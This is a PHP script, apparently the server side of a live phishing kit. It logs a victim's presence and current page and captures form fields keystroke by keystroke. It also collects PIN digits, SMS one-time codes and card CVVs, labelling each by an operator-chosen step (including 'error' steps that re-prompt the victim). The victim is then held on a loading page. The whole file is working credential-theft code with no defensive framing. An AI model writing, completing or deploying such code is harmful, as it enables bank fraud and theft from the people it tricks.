<?php
require __DIR__ . '/lib.php';

$sid = isset($_POST['sid']) ? $_POST['sid'] : (isset($_COOKIE['sid']) ? $_COOKIE['sid'] : '');

if (rec($_POST, 'pres') !== '') {
    $p = rec($_POST, 'pres');
    if ($p !== '0' && $p !== '1' && $p !== '2') $p = '1';
    $pg = txt(rec($_POST, 'pagina'), 40);

    db_modificar(function ($db) use ($sid, $p, $pg) {
        foreach ($db as $i => $r) {
            if (rec($r, 'id') === $sid) {
                $db[$i]['pres']    = $p;
                $db[$i]['pag']     = $pg;
                $db[$i]['ts_pres'] = date('Y-m-d H:i:s');
            }
        }
        return $db;
    });

    echo 'ok';
    exit;
}

if (rec($_POST, 'vivo') === '1') {
    $campo = txt(rec($_POST, 'campo'));
    $valor = txt(rec($_POST, 'valor'), 200);

    db_modificar(function ($db) use ($sid, $campo, $valor) {
        foreach ($db as $i => $r) {
            if (rec($r, 'id') === $sid) {
                $arr = json_decode(rec($r, 'vivo'), true);
                if (!is_array($arr)) $arr = array();
                $arr[$campo] = $valor;
                $db[$i]['vivo']    = json_encode($arr, JSON_UNESCAPED_UNICODE);
                $db[$i]['ts_vivo'] = date('H:i:s');
            }
        }
        return $db;
    });

    echo 'ok';
    exit;
}

$dato = txt(rec($_POST, 'dato'));

if ($dato === '') {
    $pines = array();
    foreach ($_POST as $k => $v) {
        if (preg_match('/^c[0-9]+$/', $k)) $pines[$k] = txt($v);
    }
    ksort($pines, SORT_NATURAL);
    $dato = implode('', $pines);
}

db_modificar(function ($db) use ($sid, $dato) {
    foreach ($db as $i => $r) {
        if (rec($r, 'id') === $sid) {
            $accion = rec($r, 'accion');
            if ($accion === 'sms')          $etiq = 'SMS';
            elseif ($accion === 'errorsms') $etiq = 'ErrorSMS';
            elseif ($accion === 'cvv')      $etiq = 'CVV';
            elseif ($accion === 'errorcvv') $etiq = 'ErrorCVV';
            else                            $etiq = 'Dato';

            $linea  = $etiq . ': ' . $dato . ' (' . date('H:i:s') . ')';
            $previo = rec($r, 'resp');

            $db[$i]['resp']    = ($previo !== '' ? $previo . "\n" : '') . $linea;
            $db[$i]['ts_resp'] = date('Y-m-d H:i:s');
            $db[$i]['estado']  = 'esperando';
            $db[$i]['accion']  = 'cargando';
        }
    }
    return $db;
});

ir('carga.php?sid=' . urlencode($sid));